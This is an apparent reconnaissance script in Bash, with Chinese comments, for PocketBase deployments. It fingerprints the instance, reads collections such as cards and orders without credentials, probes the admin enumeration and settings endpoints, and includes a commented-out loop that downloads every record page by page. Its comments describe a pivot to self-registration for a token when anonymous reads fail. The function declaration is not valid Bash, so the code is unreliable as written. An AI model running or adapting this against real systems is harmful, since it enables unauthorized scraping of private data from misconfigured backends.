#!/usr/bin/env bash
# PocketBase 暴露面定性：管理子域 + 匿名集合直读 + /api/health 开备份标记 + Access/WAF 卡点
# 用法: BASE=https://admin.target67.example.com bash pocketbase_exposure_probe.sh
set -u
BASE="${BASE:?need BASE like https://admin.host}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
OUT=./pb_probe_out
mkdir -p "$OUT"

probe { # $1=path $2=label
 echo "== $2 ($1)"
 curl -sS --noproxy '*' -A "$UA" -D "$OUT/${2}.hdr" \
 -o "$OUT/${2}.body" -w 'http=%{http_code} bytes=%{size_download} type=%{content_type}\n' \
 "$BASE$1" || echo '[!] curl failed'
 grep -iE '^(location|cf-mitigated|server):' "$OUT/${2}.hdr" | sed 's/^/ /' || true
 head -c 300 "$OUT/${2}.body"; echo; echo
}

# [1] 实例指纹：canBackup=true 说明是完整 PocketBase（有备份能力）
probe /api/health health

# [2] 匿名直读业务集合（不带 Authorization）—— 200 即 listRule 为空
for C in cards news products settings orders; do
 probe "/api/collections/$C/records?perPage=1" "anon_$C"
done

# [3] 集合枚举与管理设置面：通常被 Cloudflare / Access 兜住
probe /api/collections collections_enum
probe /api/settings settings

# 判据速查：
# health 200 + canBackup=true -> 完整 PocketBase 实例，管理子域暴露成立
# anon_cards / anon_news 200 + items -> listRule 为空，匿名可拖全量（misconfig 成立）
# 命中特征：items[*] 含 discarded / owner_review / verification_status 等管理端字段
# anon_* 401 -> 转 id=558 的自助注册拿 token 分支
# collections_enum 403 / settings 302 -> 只有数据面裸奔，管理面有 Access，定 low
# [4] 全量落盘（确认 200 后手工放开翻页）
# for P in 1 2 3 4 5; do curl -sS --noproxy '*' -A "$UA" \
# "$BASE/api/collections/cards/records?perPage=200&page=$P" -o "$OUT/cards_$P.json"; done
# 用 jq '.totalItems' 核对，避免只取首屏就当全量。
echo 'probe done -> '"$OUT"
